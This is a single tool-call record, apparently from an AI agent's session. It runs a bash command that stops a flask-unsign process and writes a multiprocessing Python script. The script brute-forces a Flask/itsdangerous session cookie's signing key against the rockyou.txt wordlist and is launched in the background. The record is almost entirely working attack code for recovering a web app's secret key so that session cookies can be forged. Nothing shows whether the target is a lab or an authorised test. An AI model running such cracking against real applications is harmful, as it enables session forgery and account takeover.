# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"pkill -f flask-unsign; cat \u003e /tmp/crack.py \u003c\u003c'EOF'\nfrom itsdangerous import URLSafeTimedSerializer, BadSignature\nfrom multiprocessing import Pool\nimport sys\nCOOKIE='eyJ1c2VyX2lkIjoiMTAwMzIifQ.aw4jeg.MvtsTWiFNVFDnNzBZ8MtRNuNB7Q'\n\ndef try_key(args):\n    start,end=args\n    from itsdangerous import URLSafeTimedSerializer, BadSignature\n    with open('/tmp/rockyou.txt','rb') as f:\n        f.seek(start)\n        if start\u003e0: f.readline()\n        for _ in range(end-start):\n            line=f.readline()\n            if not line: break\n            key=line.rstrip(b'\\r\\n').decode('utf-8','ignore')\n            try:\n                URLSafeTimedSerializer(key).loads(COOKIE, max_age=10**9)\n                return key\n            except BadSignature:\n                continue\n    return None\n\nif __name__=='__main__':\n    import os\n    size=os.path.getsize('/tmp/rockyou.txt')\n    n=16\n    chunks=[(size*i//n, size*(i+1)//n) for i in range(n)]\n    with Pool(n) as p:\n        for r in p.imap_unordered(try_key, chunks):\n            if r:\n                print('FOUND:'+r, flush=True); p.terminate()\nEOF\nnohup python3 /tmp/crack.py \u003e /tmp/crack_result.log 2\u003e\u00261 \u0026 echo started_$!","timeout":15},"identifier":"launch_custom_cracker"}
```

